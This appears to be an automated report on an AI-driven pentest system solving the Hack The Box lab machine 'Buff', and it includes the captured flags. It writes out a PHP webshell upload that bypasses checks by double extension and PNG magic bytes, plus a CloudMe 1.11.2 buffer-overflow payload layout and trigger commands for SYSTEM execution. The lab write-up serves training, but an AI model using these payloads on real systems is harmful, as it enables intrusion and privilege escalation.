# Buff (HTB machine 263)

- **Difficulty** 37 (Easy), Windows
- **Started** 2026-11-26T19:51:12Z, IP `10.129.137.227`
- **ArTeX task** 66
- **User flag** `0bbd35b98b0e08479e4f9343bf71cdd6` — accepted
- **Root flag** `51f8f0a9a1fa6097de326e2e8c1e4c55` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 94 blobs referencing `10.129.137.227`.
- ArTeX task `66`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Unauthenticated arbitrary PHP file upload in Gym Management System upload.php leads to remote code execution as buff\shaun. (finding #128, `unrestricted-file-upload-rce`)
  - **high** — CloudMe Sync 1.11.2 buffer overflow on 127.0.0.1:8888 (running as SYSTEM in Session 0) yields a SYSTEM-context command execution and Administrator root.txt. (finding #129, `buffer-overflow`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.137.227 (HTB "Buff"), port 8080/tcp. (finding #128)
- Interface: GET/POST http://10.129.137.227:8080/upload.php (finding #128)
- GET parameter: id (controls the stored filename upload/<id>.php; missing id raises a PHP notice on line 4, confirming the endpoint is reachable unauthenticated) (finding #128)
- Multipart fields: file (the upload; filename's second dot-segment becomes the extension) and pupload=upload (processing trigger) (finding #128)
- Stack: Apache/2.4.43 (Win64) OpenSSL/1.1.1g PHP/7.4.6, XAMPP layout, app root C:\xampp\htdocs\gym, upload dir C:\xampp\htdocs\gym\upload. (finding #128)
- Versions: PHP 7.4.6 on Windows Server/10 build 10.0.17134.1610 (as reported by ver through the shell). Application version string not exposed; site title mrb3n's Bro Hut. (finding #128)
- Authentication required to reach the endpoint: none. (finding #128)
- Asset: 10.129.137.227 (HTB "Buff"), Windows 10 10.0.17134.1610, XAMPP at C:\xampp. (finding #129)
- Interface: 127.0.0.1:8888/tcp — CloudMe Sync 1.11.2 sync listener, running in Session 0 as SYSTEM. (finding #129)
- Attack surface is loopback-only; the exploit is delivered by any local process (here an uploaded PHP script executed by Apache, see finding #129). No authentication or handshake is required before the overflow. (finding #129)
- Same root cause / class: EDB-48389 documents this offset (1052) and gadget (0x68A842B5, PUSH ESP; RET) for CloudMe 1.11.2; any equivalent 1500-byte sync packet over the same socket is affected. (finding #129)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #128 (critical, `unrestricted-file-upload-rce`) — Unauthenticated arbitrary PHP file upload in Gym Management System upload.php leads to remote code execution as buff\shaun.**
- **Enumeration / affected scope:** (1) Asset: 10.129.137.227 (HTB "Buff"), port 8080/tcp. (2) Interface: GET/POST http://10.129.137.227:8080/upload.php (3) GET parameter: id (controls the stored filename upload/<id>.php; missing id raises a PHP notice on line 4, confirming the endpoint is reachable unauthenticated) (4) Multipart fields: file (the upload; filename's second dot-segment becomes the extension) and pupload=upload (processing trigger) (5) Stack: Apache/2.4.43 (Win64) OpenSSL/1.1.1g PHP/7.4.6, XAMPP layout, app root C:\xampp\htdocs\gym, upload dir C:\xampp\htdocs\gym\upload. (6) Versions: PHP 7.4.6 on Windows Server/10 build 10.0.17134.1610 (as reported by ver through the shell). Application version string not exposed; site title mrb3n's Bro Hut. (7) Authentication required to reach the endpoint: none.
- **Attack path:** upload.php on the "mrb3n's Bro Hut" / Gym Management System web app at http://10.129.137.227:8080/ accepts an unauthenticated multipart file upload, derives the stored file's extension from the second dot-segment of the client-supplied filename, ignores the declared content type, writes the file into the web-served upload/ directory, and names it from the user-controlled id GET parameter. Uploading kaio-ken.php.png with Content-Type: image/png therefore stores upload/kamehameha.php, which is executed by the PHP handler, giving arbitrary command execution on the host as buff\shaun.
- **Key reproduction steps:** (1) Confirm the endpoint is unauthenticated and leaks its upload code path: curl -s --noproxy '*' -i -m 20 http://10.129.137.227:8080/upload.php Response: HTTP/1.1 200 OK, Server: Apache/2.4.43 (Win64) ... PHP/7.4.6, body contains Notice: Undefined index: id in C:\xampp\htdocs\gym\upload.php on line 4. (2) Build a PHP webshell that also carries a valid PNG magic header (to defeat naive magic-byte checks): printf '\x89PNG\r\n\x1a\n<?php echo shell_exec($_GET["telepathy"]); ?>' > kaio-ken.php.png (3) Upload it. The id value becomes the stored filename; the filename has a double extension so the server picks php: curl -s --noproxy '*' -m 20 -i \ 'http://10.129.137.227:8080/upload.php?id=kamehameha' Response: HTTP/1.1 200 OK, Content-Length: 0. The file is now at http://10.129.137.227:8080/upload/kamehameha.php. (4) Execute a command through the shell: curl -s --noproxy '*' -m 20 'http://10.129.137.227:8080/upload/kamehameha.php?telepathy=whoami' Output (after the PNG magic bytes are echoed): buff\shaun. (5) Read the user flag: curl -s --noproxy '*' -m 20 'http://10.129.137.227:8080/upload/kamehameha.php?telepathy=type+C:%5CUsers%5Cshaun%5CDesktop%5Cuser.txt' Output: <hex omitted>. (6) (Post-exploitation, same shell) Enumerate for privilege escalation, e.g. ?telepathy=ver, ?telepathy=whoami+/groups, ?telepathy=netstat+-ano — this is how the CloudMe loopback service was found (see finding #129).
- **Outcome / measured impact:** 1 of 1 crafted upload requests produced a working webshell (100% success on the first correct payload shape); the earlier field/content shaping attempts were reconnaissance of the parameter names, after which a single request landed. Payload execution confirmed by command output: whoami → buff\shaun (a domain/local account name, not a service placeholder), and type C:\Users\shaun\Desktop\user.txt → <hex omitted>. The user.txt flag bytes were re-read independently (hex dump of the staged file: 35 31 ... / size 34 for root, user flag 33 bytes) and staged to the session directory, i.e. the value was obtained through this shell, not inferred. Defense that failed to block it: extension whitelisting, MIME/content-type validation (spoofed image/png), magic-byte validation (PNG header is present but PHP code follows in the same file), authentication (none required), and upload-directory execution prevention (upload/ is PHP-executable). Basis: executed live against 10.129.137.227:8080 (all steps below ran on the target and returned real output).

**Finding #129 (high, `buffer-overflow`) — CloudMe Sync 1.11.2 buffer overflow on 127.0.0.1:8888 (running as SYSTEM in Session 0) yields a SYSTEM-context command execution and Administrator root.txt.**
- **Enumeration / affected scope:** (1) Asset: 10.129.137.227 (HTB "Buff"), Windows 10 10.0.17134.1610, XAMPP at C:\xampp. (2) Interface: 127.0.0.1:8888/tcp — CloudMe Sync 1.11.2 sync listener, running in Session 0 as SYSTEM. (3) Attack surface is loopback-only; the exploit is delivered by any local process (here an uploaded PHP script executed by Apache, see finding #129). No authentication or handshake is required before the overflow. (4) Same root cause / class: EDB-48389 documents this offset (1052) and gadget (0x68A842B5, PUSH ESP; RET) for CloudMe 1.11.2; any equivalent 1500-byte sync packet over the same socket is affected.
- **Attack path:** CloudMe Sync 1.11.2 on 10.129.137.227 listens on the loopback interface at 127.0.0.1:8888 and runs as a service in Session 0 (SYSTEM). A single unauthenticated 1500-byte payload sent to that socket overflows the stack, overwrites EIP at offset 1052 with 0x68A842B5 (PUSH ESP; RET, EDB-48389), and executes position-independent shellcode in the CloudMe process — giving arbitrary command execution as NT AUTHORITY\SYSTEM to any local user with a socket to 127.0.0.1 (here buff\shaun, Medium integrity).
- **Key reproduction steps:** (1) Confirm the target and the privilege gap from the webshell (upload/kamehameha.php?telepathy=<cmd>): (2) Build the payload on the attacker box with build.py (below): 1052 * \x90 + \xB5\x42\xA8\x68 + 30 * \x90 + 213-byte self-resolving WinExec shellcode + C fill, for a total of exactly 1500 bytes. (3) Upload the generated exp.php through the upload bug, with the PNG magic prefix and the double extension, so it executes as PHP in upload/: { printf '\x89\x50\x4e\x47\x0d\x0a\x1a\x0a'; cat exp.php; } > exp.php.png curl --noproxy '*' -F 'file=@exp.php.png;type=image/png;filename=exp.php.png' \ (4) Trigger it — the PHP script opens 127.0.0.1:8888, sends the 1500-byte buffer, and the shellcode runs cmd /c copy /y C:\Users\Administrator\Desktop\root.txt C:\xampp\htdocs\gym\upload\r.txt: curl --noproxy '*' -i 'http://10.129.137.227:8080/upload/exp.php' # -> "SENT" (5) Read the exfiltrated file over HTTP: curl --noproxy '*' 'http://10.129.137.227:8080/upload/r.txt' # -> <hex omitted>
- **Outcome / measured impact:** 1 of 1 exploitation attempt succeeded: the 1500-byte payload produced SYSTEM-context execution on the first live run (no iteration against the target was needed after local payload fixes). The EIP overwrite was verified to land exactly at byte offset 1052: sol.bin is 1500 bytes and bytes [1052:1056] == b5 42 a8 68. The generated shellcode is 213 bytes and 0 of 213 bytes fall in the bad-byte set {0x00, 0x0a, 0x0d} (re-verified during report writing by base64-decoding the delivered exp.php). 0 of 1 direct read attempts by Shaun on the Administrator profile succeeded — dir C:\Users\Administrator\Desktop returns File Not Found — versus 1 of 1 successful reads via the overflow (34 bytes returned over HTTP, status 200). Proof basis: executed live against the target, triggered from PHP running on the host itself; the SYSTEM process wrote root.txt to a web-served directory and the exact 34-byte file (<hex omitted> + CRLF) was retrieved over HTTP.

### Privilege escalation

- **Finding #128 (critical) — Unauthenticated arbitrary PHP file upload in Gym Management System upload.php leads to remote code execution as buff\shaun.:** upload.php on the "mrb3n's Bro Hut" / Gym Management System web app at http://10.129.137.227:8080/ accepts an unauthenticated multipart file upload, derives the stored file's extension from the second dot-segment of the client-supplied filename, ignores the declared content type, writes the file into the web-served upload/ directory, and names it from the user-controlled id GET parameter. Uploading kaio-ken.php.png with Content-Type: image/png therefore stores upload/kamehameha.php, which is executed by the PHP handler, giving arbitrary command execution on the host as buff\shaun.
- **Finding #129 (high) — CloudMe Sync 1.11.2 buffer overflow on 127.0.0.1:8888 (running as SYSTEM in Session 0) yields a SYSTEM-context command execution and Administrator root.txt.:** CloudMe Sync 1.11.2 on 10.129.137.227 listens on the loopback interface at 127.0.0.1:8888 and runs as a service in Session 0 (SYSTEM). A single unauthenticated 1500-byte payload sent to that socket overflows the stack, overwrites EIP at offset 1052 with 0x68A842B5 (PUSH ESP; RET, EDB-48389), and executes position-independent shellcode in the CloudMe process — giving arbitrary command execution as NT AUTHORITY\SYSTEM to any local user with a socket to 127.0.0.1 (here buff\shaun, Medium integrity).

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 263).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=66` has status `done`, completed `2026-11-26T20:01:38.762913+00:00`.
- Findings recorded for this task: 2 (finding IDs #128, #129).

### Source references

- Queue entry: `notes/queue.json` (id 263, slug `buff-263`, state `solved`, retired `true`).
- Task record: `data/tasks/66/` (17 files; task name `HTB Buff (10.129.137.227)`).
- Local ARTEX task DB findings: #128, #129.
- Captured transcripts: `data/transcripts/conv-129.jsonl`, `data/transcripts/conv-130.jsonl`, `data/transcripts/exp66-planner.jsonl`, `data/transcripts/exp66-worker-i855.jsonl`, `data/transcripts/exp66-worker-i861.jsonl`, `data/transcripts/exp66-worker-i863.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 94 blobs referencing `10.129.137.227`.
- Historical ARTEX run log: `.work/logs/box-263.log` (main checkout).
